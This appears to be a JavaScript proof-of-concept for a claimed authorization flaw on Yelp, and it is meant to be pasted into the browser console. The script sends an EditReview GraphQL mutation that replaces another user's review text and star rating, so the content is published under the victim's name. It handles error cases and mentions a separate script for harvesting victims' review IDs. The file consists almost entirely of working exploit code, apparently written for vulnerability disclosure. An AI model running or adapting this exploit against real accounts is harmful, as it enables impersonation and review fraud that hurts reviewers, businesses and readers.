/*
 * edit-cross-review-yelp — minimal PoC
 *
 * Paste into the DevTools console on any https://www.yelp.com page while logged in
 * as the ATTACKER account (the account that does not own the review).
 *
 * Fill REVIEW with the victim's review encid (see poc/harvest-targets.js) and TEXT
 * with the replacement body. The whole review text is replaced, star rating is set
 * from RATING.
 *
 * Put the original text back when you are done (same call, original text + rating).
 */

(async () => {
  const REVIEW = '09773aYTIbSk12Zt2sHnnQ';   // victim's review encid, 22 chars
  const BIZ    = 'cQdLIIzsExv9LF3s4s7Hzw';   // business encid (used for the return page only)
  const RATING = 5;                          // 1..5, integer
  const TEXT   = 'Replacement text that will be published under the victim\'s name.';

  const DOC = '455125ba4964e2cf3041036d2b973924ab3fe4ce4ff25bbbc8ee94ef977d9609';

  // load an envoy-served page first so the request has a clean same-origin context
  // (optional when already on yelp.com; /writeareview is never DataDome-gated)
  if (!/^https:\/\/www\.yelp\.com\/writeareview\//.test(location.href)) {
    location.href = `https://www.yelp.com/writeareview/biz/${BIZ}`;
    console.log('navigating to the composer, re-run the snippet after it loads');
    return;
  }

  const body = [{
    operationName: 'EditReview',
    variables: { input: {
      reviewEncid: REVIEW,
      rating: RATING,
      comment: TEXT,
      reviewOrigin: 'biz-details-war-button'
    } },
    extensions: {
      operationType: 'mutation',
      documentId: DOC
    }
  }];

  const r = await fetch('/gql/batch', {
    method: 'POST',
    credentials: 'include',
    headers: {
      'content-type': 'application/json',
      'x-apollo-operation-name': 'EditReview'
    },
    body: JSON.stringify(body)
  });

  const text = await r.text();
  console.log('HTTP', r.status);
  console.log(text);

  if (text.includes('EditReviewSuccess')) {
    console.log('OK — verify: https://www.yelp.com/biz/%s?hrid=%s', BIZ, REVIEW);
  } else if (text.includes('CANNOT_EDIT_TOO_OLD')) {
    console.log('Review is outside the edit window — pick a fresher one.');
  } else if (r.status === 500) {
    console.log('UPSTREAM_SERVICE_ERROR — usually a drastic change; retry, or edit text and rating separately.');
  }
})();
